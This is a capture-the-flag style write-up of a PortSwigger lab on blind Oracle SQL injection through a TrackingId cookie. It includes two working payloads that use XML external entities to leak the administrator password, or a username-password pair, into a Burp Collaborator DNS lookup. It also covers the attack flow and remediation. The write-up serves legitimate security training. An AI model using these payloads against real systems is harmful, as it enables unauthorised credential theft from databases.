# Blind SQL Injection with Out-of-Band Data Exfiltration

## Vulnerability Overview

**Vulnerability Type:** Blind SQL Injection — OOB Data Exfiltration  
**Database:** Oracle  
**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Practitioner  
**Status:** Solved

The application uses a `TrackingId` cookie in an asynchronous SQL query. The query does not affect the HTTP response, but the database can initiate external interactions.

The objective was to retrieve the password of the `administrator` user from the `users` table and authenticate with the extracted credentials.

## Source & Sink Identification

**Source:** `TrackingId` cookie.

**Sink:** Backend Oracle SQL query.

## Investigation & Detection Workflow

### 1. Identify the Injection Point

Inspect application requests for user-controlled inputs used in database queries.

The `TrackingId` cookie was identified as the injection point and tested through Burp Repeater.

### 2. Investigate Blind Behavior

The query executes asynchronously and provides no visible result.

In a real assessment, investigate using SQL syntax tests, Boolean comparisons, error behavior, timing, and DBMS fingerprinting.

### 3. Confirm OOB Capability

Use a unique Burp Collaborator domain and the OOB detection technique from the previous lab.

Observe the DNS or HTTP interaction to confirm that the database can initiate an external lookup.

### 4. Transition to Data Exfiltration

Instead of using a fixed Collaborator hostname, concatenate the result of a SQL subquery into the external entity URL.

Conceptually:

```text
<database-value>.<collaborator-domain>
```

The resulting DNS query can expose the extracted value in the queried hostname.

## Vulnerable Code Analysis

The backend source code is not provided. The conceptual vulnerable query is:

```sql
SELECT ... FROM ... WHERE tracking_id = '<USER_INPUT>';
```

Untrusted cookie data is incorporated into SQL syntax without parameterization.

## Proof of Concept (PoC)

**Injection Point:**

```http
TrackingId=INJECT_HERE
```

### Payload 1 — Extract Administrator Password

```sql
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual--
```

This payload retrieves the password of the `administrator` account and embeds it into the Collaborator hostname.

### Payload 2 — Extract Username and Password from the First Row

```sql
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT username||'-'||password FROM users WHERE ROWNUM=1)||'.BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual--
```

This version does not use a specific username condition.

The subquery:

```sql
SELECT username||'-'||password FROM users WHERE ROWNUM=1
```

retrieves the username and password from one row and concatenates them using Oracle's `||` operator.

The resulting DNS hostname will conceptually look like:

```text
username-password.BURP-COLLABORATOR-SUBDOMAIN
```

**Important:** `ROWNUM=1` retrieves only one row, not every user in the table. Without an `ORDER BY` clause, the selected row is not guaranteed to be a particular user.

Replace `BURP-COLLABORATOR-SUBDOMAIN` with your generated Collaborator domain. URL-encode the payload as required.

## Payload Breakdown

| Component | Purpose |
|---|---|
| `' UNION SELECT` | Injects an additional SQL query |
| `XMLTYPE()` | Parses the XML document |
| `EXTRACTVALUE()` | Evaluates the XML expression |
| `SELECT password FROM users...` | Retrieves the administrator password |
| `SELECT username||'-'||password FROM users WHERE ROWNUM=1` | Retrieves and concatenates username and password from one row |
| `||` | Oracle string concatenation |
| External parameter entity | Initiates external resource resolution |
| Collaborator domain | Receives the DNS interaction |
| `FROM dual--` | Completes the Oracle query and comments out the remainder |

## Attack Flow

1. Identified the `TrackingId` cookie.
2. Recognized the asynchronous blind SQL query.
3. Determined that response-based extraction was ineffective.
4. Identified Oracle-specific SQL/XML functionality.
5. Confirmed the OOB channel using Collaborator.
6. Embedded a password-retrieval subquery into the external hostname.
7. Sent the modified request.
8. Polled Collaborator and inspected the queried domain.
9. Extracted the administrator password.
10. Logged in as `administrator`.
11. Confirmed the lab was solved.

## Impact

OOB data exfiltration may allow attackers to retrieve sensitive database values even when the application does not display query results.

Potentially exposed information includes credentials and other confidential records, depending on database privileges and outbound network access.

## Remediation

- Use parameterized queries or prepared statements.
- Never concatenate untrusted cookie values into SQL.
- Restrict outbound DNS and HTTP traffic from database servers.
- Disable unsafe XML external entity processing.
- Apply least-privilege database permissions.
- Monitor unexpected external DNS queries.

## Key Learning Points

- OOB SQLi can be used for detection and data extraction.
- The first lab established the external interaction channel.
- The second lab reused that channel to retrieve database information.
- Oracle uses `||` for string concatenation.
- SQL query results can be embedded into an external hostname.
- DNS interaction details can reveal data encoded in the queried domain.
- `ROWNUM=1` can retrieve a value from one row without filtering by a specific username.
- Successful authentication confirmed the extracted password.
